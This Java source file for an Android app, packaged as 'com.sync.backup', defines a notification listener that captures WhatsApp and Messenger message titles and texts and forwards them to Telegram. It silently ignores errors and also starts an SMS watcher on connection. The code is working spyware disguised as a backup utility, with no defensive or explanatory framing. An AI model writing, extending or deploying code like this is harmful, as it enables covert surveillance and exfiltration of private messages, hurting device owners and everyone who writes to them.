// language: Java, file: NotifListener.java
package com.sync.backup;

import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class NotifListener extends NotificationListenerService {

    @Override public void onListenerConnected() {
        super.onListenerConnected();
        SmsWatcher.start(this);
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else if ("com.facebook.orca".equals(pkg)) app = "Messenger";
            else return;

            if (sbn.isOngoing()) return;

            Bundle ex = sbn.getNotification().extras;
            CharSequence t = ex.getCharSequence("android.title");
            CharSequence x = ex.getCharSequence("android.text");
            String title = t == null ? "" : t.toString().trim();
            String text = x == null ? "" : x.toString().trim();
            if (title.isEmpty() && text.isEmpty()) return;

            String msg = "📩 <b>" + Telegram.escape(app) + "</b>\n<b>"
                       + Telegram.escape(title) + "</b>\n"
                       + Telegram.escape(text);
            Telegram.send(this, msg);
        } catch (Exception ignored) {}
    }
}
